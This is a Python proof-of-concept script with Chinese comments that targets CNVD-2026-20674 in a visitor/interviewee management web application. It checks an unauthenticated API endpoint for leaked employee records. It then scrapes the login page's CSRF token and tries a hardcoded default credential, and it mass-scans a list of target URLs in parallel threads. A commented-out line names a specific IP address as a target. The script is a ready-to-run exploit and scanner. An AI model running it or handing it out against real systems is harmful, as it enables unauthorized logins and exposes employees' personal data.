import re
from concurrent.futures import ThreadPoolExecutor
import requests

# 用于禁用https的证书警告
from requests.packages.urllib3.exceptions import InsecureRequestWarning
requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

class POC:

    def __init__(self):
        self.header = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36",
        }
        self.info_path = "/api/visitor/interviewee/"
        self.login_path = "/accounts/login/"

    def verify(self, target_url):
        """漏洞验证逻辑"""
        info = False
        login = False

        if not target_url.startswith("http"):
            target_url = "http://" + target_url
        target_url = target_url.strip().rstrip("/")

        try:
            # --- 1. 信息泄露验证 ---
            try:
                res = requests.get(target_url + self.info_path,headers=self.header,timeout=10,verify=False)
                if res.status_code == 200 and "count" in res.text:
                    info = True
                    # print(f" {target_url} 存在员工信息泄露")
            except requests.RequestException:
                pass 

            # --- 2. 登录口验证与令牌动态获取 ---
            session = requests.Session()
            session.headers.update(self.header)

            try:
                r_get = session.get(
                    target_url + self.login_path, timeout=5, verify=False
                )
                content = r_get.text
                token_match = re.search(
                    r'name=["\']csrfmiddlewaretoken["\']\s+value=["\']([a-zA-Z0-9]+)["\']',
                    content,
                )

                if token_match:
                    token = token_match.group(1)

                    # 构建请求头
                    login_header = {
                        "X-CSRFToken": token,
                        "Content-Type": "application/x-www-form-urlencoded",
                        "Referer": target_url + self.login_path,
                        "Origin": target_url,
                        "Cookie": f"csrftoken={token}",
                        "Connection": "keep-alive",
                    }

                    # 构建数据包
                    data = {
                        "username": "9OmtNSYV/gdN2OZx9ElyxA==",
                        "password": "9OmtNSYV/gdN2OZx9ElyxA==",
                        "logintype": "employee",
                    }

                    res2 = session.post(
                        target_url + self.login_path,
                        headers=login_header,
                        data=data,
                        timeout=5,
                        verify=False,
                    )

                    try:
                        res2_json = res2.json()
                        res2_code = res2_json.get("ret")

                        if res2_code == 2:
                            # print(f" {target_url} 登录口开启，且存在默认弱口令账号")
                            login = True
                        elif res2_code == -1:
                            # print(f" {target_url} 登录口处于开放状态")
                            login = True
                        elif res2_code == -5:
                            # print(f" {target_url} 管理员关闭了登录口")
                            pass
                        else:
                            print(f" {target_url} 返回未知状态码: {res2_json}")
                    except Exception:
                        print(f" {target_url} 响应解析失败")

                else:
                    pass  
      
            except requests.RequestException as e:
                print(f" {target_url} 网络请求超时或中断")

            # --- 3. 漏洞判定结果输出 ---
            if info and login == False:
                print(
                    f"[结果] {target_url} 存在 信息泄露 但未开启登录口 (CNVD-2026-20674)"
                )
            elif info and login:
                print(
                    f"[结果] {target_url} 存在 【信息泄露+默认登录】 (CNVD-2026-20674)"
                )

        except Exception as e:
            print(f" {target_url} 发生未知错误: {e}")

    def batch_scan(self, file_path, threads=10):
        """批量扫描"""
        print(f" 开始批量测试, 当前线程数: {threads}")
        try:
            with open(file_path, "r", encoding="utf-8") as f:
                urls = [line.strip() for line in f.readlines() if line.strip()]

            with ThreadPoolExecutor(max_workers=threads) as run:
                run.map(self.verify, urls)
        except Exception as e:
            print(f" 打开文件失败, 原因: {e}")


if __name__ == "__main__":
    poc = POC()
    # poc.verify("http://58.221.211.30:8086")
    # 批量站点测试：
    poc.batch_scan("li.txt", threads=15)